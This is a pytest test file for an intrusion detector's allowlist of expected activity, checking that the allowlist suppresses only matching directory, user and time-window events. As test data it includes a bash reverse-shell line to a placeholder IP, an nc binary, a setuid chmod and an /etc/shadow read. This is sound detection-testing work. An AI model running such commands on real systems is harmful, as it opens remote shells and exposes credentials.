"""What an "expected activity" entry silences, and above all what it does not."""

from collections import Counter

import pytest

from chains.engine import ChainEngine
from chains.signals import tag_event
from expected import Expected, count
from node_scoring import score_event

HOUR = 3600
NOON = 1_798_200_000.0


class Rows:
    """A connection that answers one query, or fails."""

    closed = 0

    def __init__(self, *rows, error=None):
        self.rows, self.error, self.executed = list(rows), error, []

    def cursor(self):
        return self

    __enter__ = cursor

    def __exit__(self, *_):
        pass

    def execute(self, sql, params=None):
        self.executed.append((sql.split()[0], params))
        if self.error:
            raise self.error

    def fetchall(self):
        return self.rows

    def commit(self):
        pass

    rollback = commit


def entry(prefix="/tmp/build/", uid=1000, start=NOON - HOUR, end=NOON + HOUR, id=1):
    return (id, prefix, uid, start, end)


def event(exe="/tmp/build/run", args=None, uid=1000, at="2026-12-25T12:00:00+00:00"):
    comm = exe.rsplit("/", 1)[-1]
    return {
        "event_type": "execve",
        "timestamp": at,
        "pid": 5,
        "ppid": 1,
        "uid": uid,
        "comm": comm,
        "exe": exe,
        "args": args or [exe],
        "hostname": "h",
        "success": True,
    }


@pytest.fixture
def expected(monkeypatch):
    rules = Expected()
    rules.refresh(Rows(entry()))
    monkeypatch.setattr("expected._when", lambda e: e.get("epoch", NOON))
    return rules


def alerts(expected, happened):
    return score_event(happened, expected.match(happened))["is_threat"]


def test_a_program_in_the_directory_is_no_alert(expected):
    assert score_event(event())["severity"] == "high"
    assert not alerts(expected, event())
    assert not alerts(expected, event("/tmp/build//deep/er/run"))


@pytest.mark.parametrize(
    "happened",
    [
        event(uid=1001),
        event(uid=None),
        event("/tmp/run"),
        event("/tmp/building/run"),
        event("/tmp/BUILD/run"),
        event(uid=True),
        event(uid="1000"),
        event("/tmp/build/../evil/run"),
        event("/var/tmp/build/run"),
        {**event(), "epoch": NOON - 2 * HOUR},
        {**event(), "epoch": NOON + HOUR},
        {**event(), "epoch": None},
    ],
)
def test_elsewhere_someone_else_or_another_time_is(expected, happened):
    assert alerts(expected, happened)


@pytest.mark.parametrize(
    "happened",
    [
        event("/tmp/build/nc"),
        event("/tmp/build/run", ["run", "bash -i >& /dev/tcp/192.0.2.1/9 0>&1"]),
        event("/tmp/build/chmod", ["chmod", "u+s", "/tmp/build/x"]),
        event("/tmp/build/run", ["run", "/etc/shadow"]),
    ],
)
def test_any_other_finding_there_is_reported_as_before(expected, happened):
    verdict = score_event(happened, expected.match(happened))
    assert verdict["is_threat"]
    assert "world-writable" not in verdict["summary"]


def test_making_files_executable_there_is_no_alert_but_elsewhere_too_is(expected):
    def chmod(*targets):
        return event("/usr/bin/chmod", ["chmod", "+x", *targets])

    assert not alerts(expected, chmod("/tmp/build/a", "/tmp/build/b"))
    assert alerts(expected, chmod("/tmp/build/a", "/tmp/evil"))
    assert alerts(expected, chmod("/tmp"))
    assert not alerts(expected, chmod("/tmp/build/a b"))
    # One name with a space in it, which is not in the directory.
    assert alerts(expected, chmod("/tmp/build/a b/../../evil/x"))
    assert alerts(expected, chmod("x /tmp/build/a"))
    assert not alerts(expected, chmod("/home/me/a"))


@pytest.mark.parametrize(
    "script, is_alert",
    [
        ("/tmp/build/x.py", False),
        ("/home/me/x.py", False),
        ("/tmp/evil/x.py", True),
        ("/tmp/build/../evil/x.py", True),
        ("evil/x.py", True),
    ],
)
def test_a_script_is_not_excused_by_where_its_interpreter_is(
    expected, script, is_alert
):
    python = "/tmp/build/python3"
    happened = {**event(python, [python, script]), "comm": "x.py"}
    assert alerts(expected, happened) is is_alert


def test_a_chain_sees_it_as_a_weak_step_and_agrees_with_the_detector(expected):
    match = expected.match(event())
    (signal,) = tag_event(event(), match)
    assert not signal.is_alert and signal.technique == "T1059"
    engine = ChainEngine()
    engine.ingest("1-0", event(), match)
    assert engine.chains() == []
    engine.ingest("2-0", event("/tmp/build/nc"), expected.match(event("/tmp/build/nc")))
    assert len(engine.chains()) == 1


def test_only_what_was_needed_counts_as_used(expected):
    match = expected.match(event())
    assert match.used == set()
    score_event(event(), match)
    assert match.used == {1}


def test_without_a_readable_table_everything_alerts(expected):
    assert not alerts(expected, event())
    expected.refresh(Rows(error=RuntimeError("no such table")))
    assert alerts(expected, event())


def test_a_lost_connection_is_not_mistaken_for_that(expected):
    conn = Rows(error=RuntimeError("server closed the connection"))
    conn.closed = 2
    with pytest.raises(RuntimeError):
        expected.refresh(conn)
    with pytest.raises(RuntimeError):
        count(conn, Counter([1]))


def test_counting_never_stops_the_detector():
    count(Rows(error=RuntimeError("lock timeout")), Counter([1]))
    conn = Rows()
    count(conn, Counter())
    assert conn.executed == []


def test_the_path_it_was_launched_by_counts_as_well(expected):
    happened = {**event("/usr/bin/sleep", ["x"]), "launched": "/tmp/evil/x"}
    assert score_event(happened)["severity"] == "high"
    assert alerts(expected, happened)
    assert not alerts(expected, {**happened, "launched": "/tmp/build/x"})
